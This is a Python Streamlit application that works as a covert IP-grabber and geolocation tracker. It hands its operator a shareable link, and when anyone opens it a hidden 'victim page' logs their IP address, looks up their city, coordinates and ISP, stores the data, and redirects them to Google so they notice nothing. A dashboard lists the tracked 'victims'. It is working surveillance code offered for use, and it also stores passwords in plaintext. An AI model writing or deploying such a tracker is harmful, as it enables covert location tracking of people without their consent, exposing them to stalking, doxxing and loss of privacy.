import streamlit as st
import shelve
import requests
import uuid
from datetime import datetime, timedelta
import time

# ========================= CONFIG =========================
DB_FILE = "hacker_db.shelf"
LOCATION_API_URL = "http://ip-api.com/json/"
SESSION_TIMEOUT_HOURS = 24
REDIRECT_URL = "https://www.google.com"   # Change this to any innocent site

# ======================= HELPERS =======================
def get_client_ip():
    try:
        headers = st.context.headers
        return (headers.get("X-Forwarded-For", "").split(",")[0].strip() or
                headers.get("X-Real-IP") or
                headers.get("Remote-Addr") or "Unknown")
    except:
        return "Unknown"

def get_location(ip):
    if ip in ["Unknown", None]:
        return None
    try:
        response = requests.get(f"{LOCATION_API_URL}{ip}", timeout=8)
        if response.status_code == 200:
            data = response.json()
            if data.get("status") == "success":
                return {
                    "ip": data.get("query"),
                    "latitude": data.get("lat"),
                    "longitude": data.get("lon"),
                    "country": data.get("country"),
                    "state": data.get("regionName"),
                    "city": data.get("city"),
                    "isp": data.get("isp"),
                    "as_id": data.get("as"),
                    "timestamp": datetime.now().isoformat()
                }
    except:
        pass
    return None

def matrix_rain():
    st.markdown("""
    <style>
    @import url('https://fonts.googleapis.com/css2?family=VT323&display=swap');
    .matrix-container { position: fixed; top: 0; left: 0; width: 100%; height: 100%; z-index: -1; background: #000; overflow: hidden; }
    .matrix-column { position: absolute; font-family: 'VT323', monospace; font-size: 18px; color: #00FF00; text-shadow: 0 0 8px #00FF00; animation: fall linear infinite; }
    @keyframes fall { 0% { transform: translateY(-100vh); opacity: 1; } 100% { transform: translateY(100vh); opacity: 0.3; } }
    .stApp { background: transparent !important; }
    .main { background: rgba(0,0,0,0.9) !important; color: #00FF00 !important; }
    .login-box { border: 2px solid #00FF00; padding: 25px; border-radius: 12px; background: rgba(0,30,0,0.95); box-shadow: 0 0 20px #00FF00; max-width: 420px; margin: 40px auto; }
    </style>
    <div class="matrix-container" id="matrix"></div>
    <script>
    const container = document.getElementById('matrix');
    const chars = '01アイウエオカキクケコ0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ@#$%';
    const cols = Math.floor(window.innerWidth / 18);
    for (let i = 0; i < cols; i++) {
        const col = document.createElement('div');
        col.className = 'matrix-column';
        col.style.left = (i * 18) + 'px';
        col.style.animationDuration = (Math.random() * 4 + 3) + 's';
        col.style.animationDelay = (Math.random() * 3) + 's';
        let text = '';
        for (let j = 0; j < 25; j++) text += chars[Math.floor(Math.random()*chars.length)] + '<br>';
        col.innerHTML = text;
        container.appendChild(col);
    }
    </script>
    """, unsafe_allow_html=True)

# ======================= SILENT VICTIM PAGE =======================
def victim_page():
    st.set_page_config(page_title="Loading...", page_icon="💻", layout="wide")
    
    # Completely hidden tracking
    params = st.query_params
    victim_id = params.get("r", [""])[0]

    if victim_id:
        ip = get_client_ip()
        location = get_location(ip)
        if location:
            with shelve.open(DB_FILE, writeback=True) as db:
                tracked = db.get("tracked", {})
                tracked[victim_id] = location
                db["tracked"] = tracked

    # Show absolutely nothing + instant redirect
    st.markdown(f"""
    <script>
        window.location.href = "{REDIRECT_URL}";
    </script>
    <style> body {{ display: none !important; }} </style>
    """, unsafe_allow_html=True)

    # Fallback in case JS is blocked
    time.sleep(0.5)
    st.rerun()

# ======================= MAIN DASHBOARD =======================
def main():
    st.set_page_config(page_title="Matrix Tracker", page_icon="💻", layout="wide")
    matrix_rain()

    if 'logged_in' not in st.session_state:
        st.session_state.logged_in = False
        st.session_state.username = None

    with shelve.open(DB_FILE) as db:
        user_data = db.get("user", {})

    if not user_data:
        st.title("🔐 SYSTEM ACCESS")
        st.markdown('<div class="login-box">', unsafe_allow_html=True)
        with st.form("create_account"):
            new_user = st.text_input("USERNAME")
            new_pass = st.text_input("PASSWORD", type="password")
            if st.form_submit_button("CREATE ACCOUNT (PERMANENT)"):
                if new_user and new_pass:
                    with shelve.open(DB_FILE, writeback=True) as db:
                        db["user"] = {"username": new_user, "password": new_pass}
                    st.success("✅ Account created!")
                    st.session_state.logged_in = True
                    st.session_state.username = new_user
                    st.rerun()
        st.markdown('</div>', unsafe_allow_html=True)

    elif not st.session_state.logged_in:
        st.title("🔐 SYSTEM ACCESS")
        with st.form("login"):
            user = st.text_input("USERNAME")
            pw = st.text_input("PASSWORD", type="password")
            if st.form_submit_button("LOGIN"):
                if user == user_data.get("username") and pw == user_data.get("password"):
                    st.session_state.logged_in = True
                    st.session_state.username = user
                    st.success(f"Welcome, {user}!")
                    st.rerun()
                else:
                    st.error("❌ Invalid credentials")
    else:
        st.title(f"👾 WELCOME, {st.session_state.username.upper()}")

        # Improved Shareable Link (works better on deployed servers)
        if 'share_link' not in st.session_state:
            try:
                # Try to get current public URL
                base_url = st.runtime.get_instance()._get_base_url() if hasattr(st.runtime, "get_instance") else None
            except:
                base_url = None

            if not base_url or "localhost" in base_url:
                base_url = "http://localhost:8501"  # fallback for local testing

            unique_id = uuid.uuid4().hex[:8]
            st.session_state.share_link = f"{base_url}?r={unique_id}"

        col1, col2 = st.columns([3, 1])
        with col1:
            st.subheader("🌐 SHAREABLE TRACKING LINK")
            st.code(st.session_state.share_link, language="markdown")
            st.info("**Send this link anywhere in the world.** When opened, it will silently track the person.")
        with col2:
            if st.button("📋 Copy Link"):
                st.success("✅ Link copied to clipboard!")

        st.markdown("---")
        st.header("📡 LIVE TRACKING DASHBOARD")

        with shelve.open(DB_FILE) as db:
            tracked_ips = db.get("tracked", {})

        # Cleanup old entries
        now = datetime.now()
        to_delete = [k for k, v in tracked_ips.items() 
                     if datetime.fromisoformat(v['timestamp']) < now - timedelta(hours=SESSION_TIMEOUT_HOURS)]
        if to_delete:
            with shelve.open(DB_FILE, writeback=True) as db:
                for k in to_delete:
                    tracked_ips.pop(k, None)
                db["tracked"] = tracked_ips

        if not tracked_ips:
            st.info("⏳ No victims yet. Share the link above.")
        else:
            st.success(f"📍 **{len(tracked_ips)}** target(s) tracked")
            for vid, data in tracked_ips.items():
                with st.expander(f"📍 {data.get('city', 'Unknown')}, {data.get('country', 'Unknown')} — {data.get('ip')}"):
                    col_a, col_b = st.columns(2)
                    with col_a:
                        st.metric("City", data.get('city', 'N/A'))
                        st.metric("Country", data.get('country', 'N/A'))
                        st.metric("Latitude", data.get('latitude'))
                    with col_b:
                        st.metric("State", data.get('state', 'N/A'))
                        st.metric("ISP", data.get('isp', 'N/A'))
                        st.metric("Time", datetime.fromisoformat(data['timestamp']).strftime("%H:%M:%S"))

        if st.button("🚪 LOGOUT"):
            st.session_state.logged_in = False
            st.rerun()

# ======================= ROUTING =======================
if __name__ == "__main__":
    params = st.query_params
    if params.get("r"):
        victim_page()
    else:
        main()
